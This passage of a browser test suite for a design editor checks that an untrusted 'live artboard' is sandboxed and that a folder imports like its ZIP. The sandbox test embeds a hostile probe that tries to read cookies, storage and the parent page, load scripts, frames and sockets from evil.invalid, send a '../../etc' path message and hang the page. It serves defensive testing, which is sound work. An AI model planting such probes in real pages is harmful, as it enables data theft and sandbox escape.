    })
  },
  async 'a hostile live artboard is contained'() {
    const probe = component(
      '<div style="width:600px;height:400px"><p id="log">{{log}}</p><button id="hang" onClick="{{hang}}">Hang</button></div>',
      '',
      `class Component extends DCLogic {
  state = { log: '' }
  async componentDidMount() {
    const tries = {
      studio: () => parent.studio.load(),
      parent: () => parent.document.body.innerHTML,
      top: () => { top.location = 'https://evil.invalid/top' },
      storage: () => localStorage.length,
      cookie: () => document.cookie,
      popup: () => { if (!open('https://evil.invalid/popup')) throw 0 },
      fetch: () => fetch('https://evil.invalid/fetch'),
      image: () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = no; i.src = 'https://evil.invalid/i.png' }),
      script: () => new Promise((ok, no) => { const s = document.createElement('script'); s.onload = ok; s.onerror = no; s.src = 'https://evil.invalid/s.js'; document.head.append(s) }),
      frame: () => { const f = document.createElement('iframe'); f.src = 'https://evil.invalid/f'; document.body.append(f); throw 0 },
      socket: () => new Promise((ok, no) => { const w = new WebSocket('wss://evil.invalid'); w.onopen = ok; w.onerror = no }),
      rtc: () => new RTCPeerConnection(),
    }
    const log = []
    for (const [name, run] of Object.entries(tries)) try { await run(); log.push(name + ' OPEN') } catch { log.push(name) }
    parent.postMessage({ type: 'go', path: '../../etc' }, '*')
    parent.postMessage({ type: 'key', key: 'F12' }, '*')
    parent.postMessage({ type: 'issues', issues: 'x' }, '*')
    parent.postMessage('junk', '*')
    this.setState({ log: log.join(' ') + ' done' })
  }
  renderVals() { return { log: this.state.log, hang: () => setTimeout(() => { for (;;); }, 50) } }
}`,
    )
    await withStudio(async ({ page, click, saved }) => {
      await importZip(page, Buffer.from(probe), 'Probe.dc.html')
      await click('Preview')
      const live = page.frameLocator('.dc-live')
      await live.getByText('done').waitFor()
      const log = await live.locator('#log').textContent()
      console.log('     blocked: ' + log)
      assert.ok(!log.includes('OPEN'), log)
      await page.evaluate(() => {
        let last = performance.now()
        window.worst = 0
        setInterval(() => {
          const now = performance.now()
          window.worst = Math.max(window.worst, now - last)
          last = now
        }, 50)
      })
      await press(page, live.locator('#hang'))
      await page.getByText('This artboard stopped responding.').waitFor({ timeout: 12000 })
      const worst = await page.evaluate(() => window.worst)
      console.log('     longest editor gap ' + Math.round(worst) + ' ms while the artboard hung')
      assert.ok(worst < 500, 'the editor kept running')
      await click('Restart')
      await live.getByText('done').waitFor({ timeout: 12000 })
      await press(page, live.locator('#hang'))
      await page.getByText('This artboard stopped responding.').waitFor({ timeout: 12000 })
      await page.keyboard.press('Escape')
      // Stills still draw after a hang.
      await importZip(page, await zip())
      const { d } = await saved()
      assert.ok(d.frames[0].html.includes('Winter'), 'logic ran again')
    })
  },
  async 'a chosen folder imports like its ZIP'() {
    const folder = mkdtempSync(join(tmpdir(), 'sorolla-dc-'))
    try {
      for (const [path, value] of Object.entries(files)) {
        mkdirSync(dirname(join(folder, 'olive', path)), { recursive: true })
        writeFileSync(join(folder, 'olive', path), value)
      }
      await withStudio(async ({ page, click, saved }) => {
        await click('Import design')
        await page.getByLabel('Design folder').setInputFiles(join(folder, 'olive'))
        await page.locator('.import-drop').waitFor({ state: 'detached' })
        const { d } = await saved()
        assert.equal(d.frames.length, 4)
        assert.equal(d.claude.index, files['project/canvas.json'])
        assert.equal(d.claude.files['../README.md'].text, files['README.md'])
      })
    } finally {
      rmSync(folder, { recursive: true, force: true })
    }
  },
})

for (const [name, run] of Object.entries(checks)) {
  if (only && !name.includes(only)) continue
  try {
    await run()
    console.log('ok   ' + name)
  } catch (error) {
    process.exitCode = 1
    console.log('FAIL ' + name + '\n' + (error.stack ?? error))
  }
}
if (requests.length) {
  process.exitCode = 1
  console.log('Unexpected requests', requests)
}
if (errors.length) {
  process.exitCode = 1
  console.log('Page errors', errors)
}
await browser.close()
